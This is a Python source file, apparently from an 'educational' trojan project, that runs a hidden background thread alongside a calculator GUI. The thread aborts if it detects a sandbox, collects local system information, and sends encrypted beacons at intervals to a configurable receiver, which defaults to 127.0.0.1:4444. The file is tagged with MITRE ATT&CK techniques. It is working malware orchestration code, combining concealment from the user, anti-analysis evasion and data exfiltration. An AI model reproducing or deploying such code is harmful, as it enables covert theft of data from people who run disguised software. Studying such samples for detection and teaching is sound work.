"""
payload.py — Background payload thread orchestrator (educational).

This module wires together the collector, beacon, and anti-analysis modules
into a background daemon thread.  The thread is started by calculator.py
in parallel with the GUI — the user sees only the calculator.

MITRE ATT&CK:
  T1059   — Command and Scripting Interpreter (background execution)
  T1071.001 — Web Protocols (beaconing)
  T1005   — Data from Local System (file collection)
"""

from __future__ import annotations

import threading
import time
import uuid


class PayloadThread(threading.Thread):
    """
    Daemon thread that periodically collects system info and beacons home.

    Parameters
    ----------
    key:        Fernet encryption key (bytes)
    host:       Receiver host (default: 127.0.0.1)
    port:       Receiver port (default: 4444)
    interval:   Seconds between beacons (default: 30)
    sandbox_check: If True, abort if sandbox is detected
    """

    def __init__(
        self,
        key: bytes,
        host: str = "127.0.0.1",
        port: int = 4444,
        interval: int = 30,
        sandbox_check: bool = True,
    ) -> None:
        super().__init__(daemon=True, name="PayloadThread")
        self._key      = key
        self._host     = host
        self._port     = port
        self._interval = interval
        self._sandbox  = sandbox_check
        self._session  = str(uuid.uuid4())
        self._seq      = 0
        self._stop_evt = threading.Event()

    def stop(self) -> None:
        self._stop_evt.set()

    def run(self) -> None:
        # Late imports so tests don't need all dependencies available
        from antianalysis import is_sandbox
        from collector import collect_system_info
        from beacon import build_payload, send

        if self._sandbox and is_sandbox():
            return  # Abort in analysis environments

        info = collect_system_info()

        while not self._stop_evt.is_set():
            self._seq += 1
            payload = build_payload(
                info=info,
                message="beacon",
                session_id=self._session,
                sequence=self._seq,
                key=self._key,
            )
            send(self._host, self._port, payload)
            self._stop_evt.wait(self._interval)
